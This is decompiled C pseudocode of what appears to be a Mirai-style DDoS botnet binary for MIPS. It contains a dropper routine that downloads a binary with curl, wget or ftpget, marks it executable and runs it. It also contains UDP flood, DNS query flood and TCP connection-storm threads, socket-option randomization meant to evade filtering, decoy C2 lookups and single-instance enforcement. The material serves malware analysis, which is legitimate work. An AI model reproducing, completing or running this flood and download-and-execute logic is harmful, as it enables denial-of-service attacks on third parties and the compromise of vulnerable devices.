    iVar2 = util_resolve_bin_path_constprop_0(*piVar4,auStack_360);
    if (iVar2 == 0) {
      (*(code *)PTR_snprintf_0008feec)
                (auStack_160,0x100,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2718,
                 PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2728,9999,param_1);
      local_54 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + 0x3384;
      local_50 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2700;
      local_44 = (undefined *)0x0;
      local_60 = auStack_360;
      local_5c = puVar5;
      local_58 = puVar6;
      local_4c = param_2;
      local_48 = auStack_160;
      iVar2 = util_run_tool(&local_60);
      if (iVar2 != 0) goto LAB_0001e81c;
      iVar2 = util_verify_elf_magic(param_2);
      piVar4 = piVar4 + 1;
      if (iVar2 != 0) {
        return 1;
      }
    }
    else {
LAB_0001e81c:
      piVar4 = piVar4 + 1;
    }
  }
  local_3c[0] = *(int *)PTR_s_usr_bin_curl_0009006c;
  local_3c[3] = 0;
  local_3c[1] = *(undefined4 *)PTR_s_bin_curl_00090070;
  puVar5 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x26fc;
  puVar6 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x26f8;
  local_3c[2] = *(undefined4 *)PTR_s_usr_local_bin_curl_00090074;
  do {
    while( true ) {
      if (*piVar3 == 0) {
        iVar2 = util_resolve_bin_path_constprop_0
                          (*(undefined4 *)PTR_s_usr_bin_ftpget_00090078,auStack_360);
        if (iVar2 != 0) {
          return 0xffffffff;
        }
        local_5c = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x26f4;
        local_58 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x26f0;
        local_54 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x26e8;
        local_50 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x26e4;
        local_40 = 0;
        local_4c = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2728;
        local_60 = auStack_360;
        local_48 = (undefined1 *)param_1;
        local_44 = param_2;
        iVar2 = util_run_tool(&local_60);
        if (iVar2 == 0) {
          iVar2 = util_verify_elf_magic(param_2);
          if (iVar2 != 0) {
            return 1;
          }
          return 0xffffffff;
        }
        return 0xffffffff;
      }
      iVar2 = util_resolve_bin_path_constprop_0(*piVar3,auStack_360);
      if (iVar2 == 0) break;
LAB_0001e90c:
      piVar3 = piVar3 + 1;
    }
    (*(code *)PTR_snprintf_0008feec)
              (auStack_160,0x100,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2718,
               puVar1 + -0x2728,9999,param_1);
    local_4c = (undefined *)0x0;
    local_60 = auStack_360;
    local_5c = puVar5;
    local_58 = puVar6;
    local_54 = param_2;
    local_50 = auStack_160;
    iVar2 = util_run_tool(&local_60);
    if (iVar2 != 0) goto LAB_0001e90c;
    iVar2 = util_verify_elf_magic(param_2);
    piVar3 = piVar3 + 1;
    if (iVar2 != 0) {
      return 1;
    }
  } while( true );
}

// ---- util_download_bin_with_tools @ 0001e998 ----

undefined4 util_download_bin_with_tools(int param_1,int param_2)

{
  int iVar1;
  undefined4 uVar2;
  
  if (param_1 == 0) {
    return 0xffffffff;
  }
  if (param_2 == 0) {
    return 0xffffffff;
  }
  iVar1 = util_http_download_file
                    (PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2728,9999,param_1,param_2);
  if ((0 < iVar1) && (iVar1 = util_verify_elf_magic(param_2), iVar1 != 0)) {
    return 1;
  }
  uVar2 = util_download_bin_with_tools_part_0(param_1,param_2);
  return uVar2;
}

// ---- util_run_external_method @ 0001ea58 ----

undefined4 util_run_external_method(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined *puVar1;
  int iVar2;
  undefined *puVar3;
  undefined1 auStack_168 [128];
  undefined1 auStack_e8 [64];
  undefined4 local_a8;
  undefined1 auStack_a4 [60];
  undefined1 *local_68;
  undefined *local_64;
  int local_60;
  undefined1 *local_5c;
  undefined1 *local_58;
  undefined *local_54;
  undefined *local_50;
  undefined *local_4c;
  undefined4 local_48;
  undefined1 auStack_44 [16];
  undefined1 auStack_34 [20];
  
  if (param_1 == 0) {
    return 0xffffffff;
  }
  if (param_2 != 0) {
    local_a8 = 0;
    (*(code *)PTR_memset_0008fea8)(auStack_a4,0,0x3c);
    util_get_binary_arch(&local_a8,0x40);
    iVar2 = (*(code *)PTR_strcmp_0008ff1c)
                      (&local_a8,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x287c);
    if (iVar2 == 0) {
      puVar3 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2874;
    }
    else {
      iVar2 = (*(code *)PTR_strcmp_0008ff1c)
                        (&local_a8,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x286c);
      if (iVar2 == 0) {
        puVar3 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x26dc;
      }
      else {
        iVar2 = (*(code *)PTR_strcmp_0008ff1c)
                          (&local_a8,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2858);
        if (iVar2 == 0) {
          puVar3 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2850;
        }
        else {
          iVar2 = (*(code *)PTR_strcmp_0008ff1c)
                            (&local_a8,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2848);
          puVar3 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90;
          if (iVar2 == 0) {
            puVar3 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x26d8;
          }
          else {
            iVar2 = (*(code *)PTR_strcmp_0008ff1c)
                              (&local_a8,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2840);
            puVar1 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90;
            puVar3 = puVar3 + -0x2840;
            if (iVar2 != 0) {
              iVar2 = (*(code *)PTR_strcmp_0008ff1c)
                                (&local_a8,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x283c);
              puVar3 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90;
              if (iVar2 == 0) {
                puVar3 = puVar1 + -0x283c;
              }
              else {
                iVar2 = (*(code *)PTR_strcmp_0008ff1c)
                                  (&local_a8,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2834
                                  );
                puVar3 = puVar3 + -0x2834;
                if (iVar2 != 0) {
                  return 0xffffffff;
                }
              }
            }
          }
        }
      }
    }
    (*(code *)PTR_snprintf_0008feec)
              (auStack_e8,0x40,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x26d0,puVar3);
    (*(code *)PTR_snprintf_0008feec)
              (auStack_168,0x80,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x26c4,puVar3);
    iVar2 = (*(code *)PTR_access_00090028)(auStack_168,1);
    if (iVar2 != 0) {
      iVar2 = util_download_bin_with_tools(auStack_e8,auStack_168);
      if (iVar2 < 1) {
        return 0xffffffff;
      }
      (*(code *)PTR_chmod_00090080)(auStack_168,0x1ed);
    }
    iVar2 = util_verify_elf_magic(auStack_168);
    puVar3 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90;
    if (iVar2 != 0) {
      (*(code *)PTR_snprintf_0008feec)
                (auStack_34,0x10,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x25b8,param_3);
      (*(code *)PTR_snprintf_0008feec)(auStack_44,0x10,puVar3 + -0x25b8,param_4);
      puVar3 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90;
      iVar2 = (*(code *)PTR_strcmp_0008ff1c)
                        (param_1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2aac);
      puVar1 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90;
      local_64 = puVar3 + -0x2aac;
      if (iVar2 == 0) {
        local_54 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + 0x3440;
        local_50 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2878;
        local_4c = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2648;
        local_48 = 0;
      }
      else {
        iVar2 = (*(code *)PTR_strcmp_0008ff1c)
                          (param_1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2aa8);
        local_64 = puVar1 + -0x2aa8;
        if (iVar2 != 0) {
          return 0xffffffff;
        }
        local_54 = (undefined *)0x0;
      }
      local_68 = auStack_168;
      local_60 = param_2;
      local_5c = auStack_34;
      local_58 = auStack_44;
      (*(code *)PTR_execv_0008ffbc)(auStack_168,&local_68);
    }
  }
  return 0xffffffff;
}

// ---- ensure_single_instance @ 0001eddc ----

int ensure_single_instance(undefined4 param_1)

{
  undefined2 uVar3;
  int iVar1;
  int iVar2;
  int iVar4;
  undefined2 local_30;
  undefined2 uStack_2e;
  undefined4 local_2c;
  undefined4 local_28;
  undefined4 local_24;
  
  local_2c = 0;
  local_28 = 0;
  local_24 = 0;
  uStack_2e = 0;
  local_30 = 2;
  uVar3 = (*(code *)PTR_htons_0008ff00)();
  _local_30 = CONCAT22(local_30,uVar3);
  local_2c = (*(code *)PTR_inet_addr_0009000c)
                       (PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x26b8);
  iVar4 = 4;
  while( true ) {
    iVar1 = (*(code *)PTR_socket_0008fefc)(2,1,0);
    if (iVar1 < 0) {
      return 0;
    }
    iVar2 = (*(code *)PTR_bind_00090048)(iVar1,&local_30,0x10);
    if (iVar2 == 0) break;
    (*(code *)PTR_close_0008fecc)(iVar1);
    evict_udp_port_holders(param_1);
    iVar4 = iVar4 + -1;
    (*(code *)PTR_usleep_00090084)(150000);
    if (iVar4 == 0) {
      return -1;
    }
  }
  return iVar1;
}

// ---- rand_next @ 0001ef20 ----

void rand_next(void)

{
  longlong lVar1;
  undefined *puVar2;
  uint uVar3;
  int iVar4;
  uint uVar5;
  
  puVar2 = PTR_PTR_0008ff24;
  uVar3 = *(ushort *)(PTR_PTR_0008ff24 + -0x41c) + 1 & 0xfff;
  *(short *)(PTR_PTR_0008ff24 + -0x41c) = (short)uVar3;
  iVar4 = uVar3 * 4;
  lVar1 = (ulonglong)*(uint *)(puVar2 + iVar4 + 0xc54) * 0x495e +
          (ulonglong)*(uint *)(PTR_PTR_0008ff24 + -0x418);
  uVar3 = (uint)((ulonglong)lVar1 >> 0x20);
  uVar5 = uVar3 + (int)lVar1;
  if (uVar5 < uVar3) {
    uVar5 = uVar5 + 1;
    uVar3 = uVar3 + 1;
  }
  *(uint *)(PTR_PTR_0008ff24 + -0x418) = uVar3;
  *(uint *)(puVar2 + iVar4 + 0xc54) = -2 - uVar5;
  return;
}

// ---- rand_str @ 0001efb0 ----

void rand_str(int param_1,int param_2)

{
  undefined1 uVar1;
  int iVar2;
  
  for (iVar2 = 0; iVar2 < param_2; iVar2 = iVar2 + 1) {
    uVar1 = rand_next();
    *(undefined1 *)(param_1 + iVar2) = uVar1;
  }
  return;
}

// ---- backoff_init @ 0001f00c ----

void backoff_init(undefined4 *param_1,int param_2)

{
  *param_1 = 5;
  param_1[1] = 0;
  if (param_2 < 1) {
    param_2 = 10;
  }
  param_1[2] = param_2;
  return;
}

// ---- backoff_wait @ 0001f028 ----
int backoff_wait(int *param_1,int param_2)

{
  int iVar1;
  uint uVar2;
  double extraout_f0_1;
  double dVar3;
  uint in_fcsr;
  
  if (param_2 == 0) {
    if (*param_1 < 5) {
      *param_1 = 5;
    }
    dVar3 = (double)*param_1;
    uVar2 = rand_next();
    dVar3 = ((double)(uVar2 % 100) * dVar3 * extraout_f0_1) /
            *(double *)(PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2680);
    if ((((in_fcsr | 3) ^ 2) & 3) == 0) {
      dVar3 = ROUND(dVar3);
    }
    else {
      dVar3 = FLOOR(dVar3);
    }
    (*(code *)PTR_sleep_0008ff14)((int)dVar3 + *param_1);
    iVar1 = *param_1 << 1;
    if (0x3c < iVar1) {
      iVar1 = 0x3c;
    }
    *param_1 = iVar1;
    if (param_1[1] < 1000000) {
      param_1[1] = param_1[1] + 1;
    }
    iVar1 = param_1[1];
  }
  else {
    *param_1 = 5;
    param_1[1] = 0;
    iVar1 = 0;
  }
  return iVar1;
}

// ---- backoff_reset @ 0001f170 ----

void backoff_reset(undefined4 *param_1)

{
  *param_1 = 5;
  param_1[1] = 0;
  return;
}

// ---- hpack_int_len @ 0001f180 ----

void hpack_int_len(int param_1,int param_2,int param_3,uint param_4)

{
  int iVar1;
  byte *pbVar2;
  int iVar3;
  
  iVar3 = (1 << (param_4 & 0x1f)) + -1;
  iVar1 = param_2 + 1;
  if (param_3 < iVar3) {
    *(undefined1 *)(param_1 + param_2) = (char)param_3;
    return;
  }
  *(undefined1 *)(param_1 + param_2) = (char)iVar3;
  param_3 = param_3 - iVar3;
  while( true ) {
    pbVar2 = (byte *)(param_1 + iVar1);
    iVar1 = iVar1 + 1;
    if (param_3 < 0x80) break;
    *(byte *)(param_1 + iVar1 + -1) = (byte)param_3 | 0x80;
    param_3 = param_3 >> 7;
  }
  *pbVar2 = (byte)param_3;
  return;
}

// ---- fake_dns_lookups @ 0001f1e0 ----

void fake_dns_lookups(void)

{
  int iVar1;
  int *piVar2;
  undefined *puVar3;
  undefined1 auStack_40 [4];
  undefined4 local_3c;
  undefined4 local_38;
  int local_20 [3];
  
  local_20[0] = 0;
  (*(code *)PTR_memset_0008fea8)(auStack_40,0,0x20);
  local_3c = 2;
  local_38 = 2;
  puVar3 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2678;
  for (piVar2 = (int *)PTR_decoy_c2_hosts_00090088; *piVar2 != 0; piVar2 = piVar2 + 1) {
    iVar1 = (*(code *)PTR_getaddrinfo_0009008c)(*piVar2,puVar3,auStack_40,local_20);
    if ((iVar1 == 0) && (local_20[0] != 0)) {
      (*(code *)PTR_freeaddrinfo_00090090)();
      local_20[0] = 0;
    }
  }
  return;
}

// ---- tcpbypass_new_sock @ 0001f2bc ----
int tcpbypass_new_sock(void)

{
  int iVar1;
  uint uVar2;
  undefined4 uVar3;
  undefined4 uVar4;
  undefined4 local_30;
  int local_2c;
  int local_28;
  int local_24;
  int local_20 [2];
  int *local_18;
  
  iVar1 = (*(code *)PTR_socket_0008fefc)(2,2,0);
  if (iVar1 < 0) {
    return -1;
  }
  uVar2 = rand_next();
  uVar2 = uVar2 % 100;
  if (uVar2 < 0xf) {
    uVar2 = rand_next();
    local_20[0] = uVar2 % 3 + 1;
  }
  else if (uVar2 < 0x1e) {
    uVar2 = rand_next();
    local_20[0] = (uVar2 & 0x1f) + 0x20;
  }
  else if (uVar2 < 0x32) {
    uVar2 = rand_next();
    local_20[0] = (uVar2 & 0x3f) + 0x40;
  }
  else if (uVar2 < 0x46) {
    uVar2 = rand_next();
    local_20[0] = (uVar2 & 0x3f) + 0x80;
  }
  else {
    local_20[0] = 0xff;
    if (uVar2 < 0x55) {
      uVar2 = rand_next();
      local_20[0] = uVar2 % 0x37 + 200;
    }
  }
  (*(code *)PTR_setsockopt_0008ff44)(iVar1,0,2,local_20,4);
  uVar2 = rand_next();
  uVar2 = uVar2 % 100;
  local_24 = 0;
  if (4 < uVar2) {
    if (uVar2 < 10) {
      uVar2 = rand_next();
      local_24 = (uVar2 & 0xff) + 1;
    }
    else if (uVar2 < 0x55) {
      uVar2 = rand_next();
      local_24 = uVar2 % 0xfc00 + 0x400;
    }
    else {
      uVar2 = rand_next();
      local_24 = 0xffff - (uVar2 & 0x3ff);
    }
  }
  local_18 = &local_24;
  (*(code *)PTR_setsockopt_0008ff44)(iVar1,0xffff,0x1002,local_18,4);
  (*(code *)PTR_setsockopt_0008ff44)(iVar1,0xffff,0x1001,local_18,4);
  uVar2 = rand_next();
  uVar2 = uVar2 % 100;
  local_28 = 0x58;
  if ((4 < uVar2) && (local_28 = 0x218, 9 < uVar2)) {
    if (uVar2 < 0x50) {
      uVar2 = rand_next();
      local_28 = uVar2 % 0x39c + 0x218;
    }
    else {
      uVar2 = rand_next();
      local_28 = 0x5b4 - uVar2 % 100;
    }
  }
  (*(code *)PTR_setsockopt_0008ff44)(iVar1,6,2,&local_28,4);
  uVar2 = rand_next();
  uVar2 = uVar2 % 100;
  if (uVar2 < 0x2d) {
    local_30 = 1;
    local_2c = 0;
LAB_0001f510:
    uVar4 = 8;
    uVar3 = 0x80;
  }
  else {
    if (uVar2 < 0x3c) {
      local_30 = 1;
      uVar2 = rand_next();
      local_2c = uVar2 % 0x1e + 1;
      goto LAB_0001f510;
    }
    if (0x47 < uVar2) goto LAB_0001f538;
    local_30 = 1;
    uVar4 = 4;
    uVar3 = 8;
  }
  (*(code *)PTR_setsockopt_0008ff44)(iVar1,0xffff,uVar3,&local_30,uVar4);
LAB_0001f538:
  local_30 = 1;
  (*(code *)PTR_setsockopt_0008ff44)(iVar1,0xffff,4,&local_30,4);
  (*(code *)PTR_setsockopt_0008ff44)(iVar1,6,1,&local_30,4);
  (*(code *)PTR_fcntl_00090094)(iVar1,4,0x80);
  return iVar1;
}

// ---- fake_attack_burst @ 0001f73c ----

void fake_attack_burst(void)

{
  byte bVar1;
  int iVar2;
  char *pcVar3;
  short sVar4;
  int *piVar5;
  char local_78 [64];
  undefined2 local_38;
  undefined2 local_36;
  undefined4 local_34;
  
  iVar2 = 0;
  do {
    bVar1 = (byte)iVar2;
    pcVar3 = local_78 + iVar2;
    iVar2 = iVar2 + 1;
    *pcVar3 = (bVar1 & 0x1f) + 0x41;
  } while (iVar2 != 0x40);
  iVar2 = (*(code *)PTR_socket_0008fefc)(2,1,0);
  if (-1 < iVar2) {
    for (piVar5 = (int *)(PTR_PTR_0008ff24 + -0x1e60); *piVar5 != 0; piVar5 = piVar5 + 1) {
      local_38 = 2;
      local_34 = (*(code *)PTR_inet_addr_0009000c)();
      sVar4 = 0x35;
      do {
        local_36 = (*(code *)PTR_htons_0008ff00)(sVar4);
        sVar4 = sVar4 + 100;
        (*(code *)PTR_sendto_00090010)(iVar2,local_78,0x40,0x4000,&local_38,0x10);
      } while (sVar4 != 0x1c5);
    }
    (*(code *)PTR_close_0008fecc)(iVar2);
  }
  return;
}

// ---- udpflood_thread @ 0001f88c ----
undefined4 udpflood_thread(undefined4 *param_1)

{
  ushort uVar1;
  int iVar2;
  uint uVar3;
  undefined2 uVar6;
  int iVar4;
  uint uVar5;
  int extraout_v1;
  uint extraout_v1_00;
  int *piVar7;
  int *piVar8;
  undefined4 uVar9;
  int iVar10;
  int iVar11;
  int iVar12;
  int local_160 [64];
  undefined4 local_60;
  undefined4 local_5c;
  undefined4 local_58;
  undefined4 local_54;
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40 [2];
  undefined4 *local_38;
  int *local_34;
  int *local_30;
  int local_2c;
  
  uVar1 = *(ushort *)(param_1 + 1);
  uVar9 = *param_1;
  (*(code *)PTR___time64_0008ff40)(0);
  local_50 = 0x20000;
  local_38 = local_40;
  local_34 = local_160;
  iVar12 = param_1[2];
  local_48 = 0;
  local_44 = 0;
  iVar11 = 0x40;
  iVar10 = 0;
  local_4c = uVar9;
  do {
    iVar2 = (*(code *)PTR_socket_0008fefc)(2,1,0);
    if (-1 < iVar2) {
      local_5c = 0;
      local_58 = 0;
      local_54 = 0;
      local_60._2_2_ = 0;
      local_60._0_2_ = 2;
      uVar3 = rand_next();
      uVar6 = (*(code *)PTR_htons_0008ff00)(uVar3 % 0xfc00 + 0x400 & 0xffff);
      local_60 = CONCAT22(local_60._0_2_,uVar6);
      local_5c = 0;
      iVar4 = (*(code *)PTR_bind_00090048)(iVar2,&local_60,0x10);
      if (iVar4 < 0) {
        (*(code *)PTR_close_0008fecc)(iVar2);
      }
      else {
        local_40[0] = 0x400000;
        (*(code *)PTR_setsockopt_0008ff44)(iVar2,0xffff,0x1001,local_38,4);
        (*(code *)PTR_fcntl_00090094)(iVar2,4,0x80);
        piVar8 = local_34 + iVar10;
        iVar10 = iVar10 + 1;
        *piVar8 = iVar2;
      }
    }
    iVar11 = iVar11 + -1;
  } while (iVar11 != 0);
  if (iVar10 != 0) {
    iVar11 = (*(code *)PTR_malloc_0008ffdc)(0x578);
    piVar8 = local_160;
    if (iVar11 == 0) {
      iVar11 = 0;
      do {
        iVar11 = iVar11 + 1;
        (*(code *)PTR_close_0008fecc)(*piVar8);
        piVar8 = piVar8 + 1;
      } while (iVar10 != iVar11);
    }
    else {
      rand_str(iVar11,0x578);
      local_38 = &local_60;
      while ((*(code *)PTR___time64_0008ff40)(0), extraout_v1_00 < (uint)(iVar12 + extraout_v1)) {
        uVar3 = (uint)uVar1;
        if (uVar1 == 0) {
          uVar3 = rand_next();
          uVar3 = uVar3 % 0xfffe + 1 & 0xffff;
        }
        uVar5 = rand_next();
        iVar2 = 0;
        local_60 = uVar5 % 0xe0 + 0x20;
        piVar7 = piVar8;
        do {
          local_34 = (int *)*piVar7;
          local_30 = piVar7;
          local_2c = iVar2;
          (*(code *)PTR_setsockopt_0008ff44)(local_34,0,2,local_38,4);
          uVar6 = (*(code *)PTR_htons_0008ff00)(uVar3);
          local_50 = CONCAT22(local_50._0_2_,uVar6);
          (*(code *)PTR_sendto_00090010)(local_34,iVar11,0x578,0x4040,&local_50,0x10);
          iVar2 = local_2c + 1;
          piVar7 = local_30 + 1;
        } while (iVar10 != iVar2);
      }
      (*(code *)PTR_free_0008ffe4)(iVar11);
      iVar11 = 0;
      do {
        iVar11 = iVar11 + 1;
        (*(code *)PTR_close_0008fecc)(*piVar8);
        piVar8 = piVar8 + 1;
      } while (iVar10 != iVar11);
    }
  }
  return 0;
}

// ---- get_local_ip @ 0001fc30 ----

undefined4 get_local_ip(void)

{
  int iVar1;
  undefined4 uVar2;
  undefined2 uVar3;
  undefined1 auStack_38 [4];
  undefined4 local_34;
  undefined2 local_28;
  undefined2 uStack_26;
  undefined4 local_24;
  undefined4 local_20;
  undefined4 local_1c;
  undefined4 local_18 [3];
  
  iVar1 = (*(code *)PTR_socket_0008fefc)(2,1,0);
  if (iVar1 < 0) {
    uVar2 = (*(code *)PTR_inet_addr_0009000c)
                      (PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x26b8);
    return uVar2;
  }
  local_24 = 0;
  local_20 = 0;
  local_1c = 0;
  uStack_26 = 0;
  local_28 = 2;
  local_24 = (*(code *)PTR_inet_addr_0009000c)
                       (PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x26a4);
  uVar3 = (*(code *)PTR_htons_0008ff00)(0x35);
  _local_28 = CONCAT22(local_28,uVar3);
  (*(code *)PTR_connect_0008ff04)(iVar1,&local_28,0x10);
  local_18[0] = 0x10;
  (*(code *)PTR_getsockname_00090050)(iVar1,auStack_38,local_18);
  (*(code *)PTR_close_0008fecc)(iVar1);
  return local_34;
}

// ---- dns_thread @ 0001fd40 ----
undefined4 dns_thread(undefined4 *param_1)

{
  undefined *puVar1;
  int iVar2;
  undefined2 uVar5;
  uint uVar3;
  int iVar4;
  int extraout_v1;
  uint extraout_v1_00;
  char *pcVar6;
  int iVar7;
  int iVar8;
  short sVar9;
  int iVar10;
  undefined4 uVar11;
  undefined2 local_248;
  undefined2 local_246;
  undefined4 local_244;
  undefined4 local_240;
  char local_23c [500];
  undefined2 local_48;
  undefined2 uStack_46;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38 [2];
  int local_30;
  int local_2c;
  
  sVar9 = *(short *)(param_1 + 1);
  uVar11 = *param_1;
  if (sVar9 == 0) {
    sVar9 = 0x35;
  }
  (*(code *)PTR___time64_0008ff40)(0);
  iVar10 = param_1[2];
  iVar2 = (*(code *)PTR_socket_0008fefc)(2,1,0x11);
  if (-1 < iVar2) {
    local_38[0] = 0x100000;
    (*(code *)PTR_setsockopt_0008ff44)(iVar2,0xffff,0x1001,local_38,4);
    local_44 = 0;
    local_40 = 0;
    local_3c = 0;
    uStack_46 = 0;
    local_48 = 2;
    uVar5 = (*(code *)PTR_htons_0008ff00)(sVar9);
    puVar1 = PTR_PTR_0008ff24;
    _local_48 = CONCAT22(local_48,uVar5);
    local_44 = uVar11;
    while ((*(code *)PTR___time64_0008ff40)(0), extraout_v1_00 < (uint)(iVar10 + extraout_v1)) {
      (*(code *)PTR_memset_0008fea8)(&local_248,0,0x200);
      iVar8 = 0xd;
      local_248 = rand_next();
      local_246 = 0x120;
      local_244 = 0x10000;
      local_240 = 0x10000;
      local_23c[0] = '\x06';
      do {
        uVar3 = rand_next();
        pcVar6 = (char *)((int)&local_248 + iVar8);
        iVar8 = iVar8 + 1;
        *pcVar6 = (char)(uVar3 % 0x1a) + 'a';
      } while (iVar8 != 0x13);
      iVar8 = 0x13;
      uVar3 = rand_next();
      pcVar6 = *(char **)(puVar1 + (uVar3 & 7) * 4 + -0x1e80);
      while (*pcVar6 != '\0') {
        iVar4 = (*(code *)PTR_strchr_00090018)(pcVar6,0x2e);
        iVar7 = iVar4 - (int)pcVar6;
        if (iVar4 == 0) {
          iVar7 = (*(code *)PTR_strlen_0008ff0c)(pcVar6);
        }
        *(char *)((int)&local_248 + iVar8) = (char)iVar7;
        local_30 = iVar8 + 1;
        local_2c = iVar7;
        (*(code *)PTR_memcpy_0008ffd4)((int)&local_248 + iVar8 + 1,pcVar6);
        iVar8 = local_2c + local_30;
        if (iVar4 == 0) break;
        pcVar6 = (char *)(iVar4 + 1);
      }
      *(undefined1 *)((int)&local_246 + iVar8) = 0xff;
      *(undefined1 *)((int)&local_244 + iVar8) = 1;
      *(undefined1 *)((int)&local_244 + iVar8 + 3) = 0x29;
      *(undefined1 *)((int)&local_240 + iVar8) = 0x10;
      *(undefined1 *)((int)&local_248 + iVar8) = 0;
      *(undefined1 *)((int)&local_248 + iVar8 + 1) = 0;
      *(undefined1 *)((int)&local_246 + iVar8 + 1) = 0;
      *(undefined1 *)((int)&local_244 + iVar8 + 1) = 0;
      *(undefined1 *)((int)&local_244 + iVar8 + 2) = 0;
      *(undefined1 *)((int)&local_240 + iVar8 + 1) = 0;
      *(undefined1 *)((int)&local_240 + iVar8 + 2) = 0;
      *(undefined1 *)((int)&local_240 + iVar8 + 3) = 0;
      local_23c[iVar8] = '\0';
      local_23c[iVar8 + 1] = '\0';
      local_23c[iVar8 + 2] = '\0';
      local_23c[iVar8 + 3] = '\0';
      (*(code *)PTR_sendto_00090010)(iVar2,&local_248,iVar8 + 0x10,0x40,&local_48,0x10);
    }
    (*(code *)PTR_close_0008fecc)(iVar2);
  }
  return 0;
}

// ---- tcpstorm_thread @ 0002005c ----
undefined4 tcpstorm_thread(undefined4 *param_1)

{
  undefined2 uVar5;
  int iVar1;
  int iVar2;
  int *piVar3;
  int iVar4;
  undefined1 uVar6;
  int extraout_v1;
  uint extraout_v1_00;
  uint extraout_v1_01;
  undefined1 *puVar7;
  uint uVar8;
  undefined4 uVar9;
  int *piVar10;
  int *piVar11;
  int local_2b0;
  uint local_2ac;
  int local_1b0 [55];
  undefined4 local_d4;
  undefined1 local_d0 [96];
  undefined2 local_70;
  undefined2 uStack_6e;
  undefined4 local_6c;
  undefined4 local_68;
  undefined4 local_64;
  int local_60 [7];
  undefined4 local_44;
  uint local_40;
  int *local_3c;
  int *local_38;
  undefined4 *local_34;
  int *local_30;
  int *local_2c;
  
  uVar9 = *param_1;
  uVar8 = (uint)*(ushort *)(param_1 + 1);
  (*(code *)PTR___time64_0008ff40)(0);
  local_40 = param_1[2] + extraout_v1;
  uStack_6e = 0;
  local_70 = 2;
  local_68 = 0;
  local_64 = 0;
  local_6c = uVar9;
  if (uVar8 == 0) {
    uVar8 = rand_next(0);
    uVar8 = uVar8 % 0xfffe + 1 & 0xffff;
  }
  piVar11 = local_1b0;
  uVar5 = (*(code *)PTR_htons_0008ff00)(uVar8);
  _local_70 = CONCAT22(local_70,uVar5);
  (*(code *)PTR_memset_0008fea8)(piVar11,0xff,0xdc);
  local_60[0] = 0;
  local_60[2] = 0;
  local_44 = 1;
  local_3c = &local_44;
  local_38 = local_60;
  local_60[1] = 3;
  local_34 = (undefined4 *)0x186a0;
  local_30 = &local_2b0;
  local_60[3] = 0;
  piVar10 = piVar11;
  do {
    (*(code *)PTR___time64_0008ff40)(0);
    if (local_40 <= extraout_v1_00) break;
    iVar1 = (*(code *)PTR_socket_0008fefc)(2,2,0);
    if (-1 < iVar1) {
      (*(code *)PTR_setsockopt_0008ff44)(iVar1,6,1,local_3c,4);
      (*(code *)PTR_setsockopt_0008ff44)(iVar1,0xffff,8,local_3c,4);
      (*(code *)PTR_setsockopt_0008ff44)(iVar1,0xffff,0x43,local_38,0x10);
      uVar8 = (*(code *)PTR_fcntl_00090094)(iVar1,3,0);
      (*(code *)PTR_fcntl_00090094)(iVar1,4,uVar8 | 0x80);
      iVar2 = (*(code *)PTR_connect_0008ff04)(iVar1,&local_70,0x10);
      if ((iVar2 < 0) &&
         (piVar3 = (int *)(*(code *)PTR___errno_location_0009009c)(), *piVar3 == 0x96)) {
        local_2ac = 0x40000;
        local_2b0 = iVar1;
        iVar4 = (*(code *)PTR_poll_000900a0)(local_30,1,3000);
        iVar2 = -1;
        if ((0 < iVar4) && ((local_2ac & 4) != 0)) {
          local_d4 = 4;
          (*(code *)PTR_getsockopt_000900a4)(iVar1,0xffff,0x1007,local_60 + 4,&local_d4);
          iVar2 = -(uint)(local_60[4] != 0);
        }
      }
      (*(code *)PTR_fcntl_00090094)(iVar1,4,uVar8);
      if (iVar2 == 0) {
        *piVar10 = iVar1;
      }
      else {
        (*(code *)PTR_close_0008fecc)(iVar1);
      }
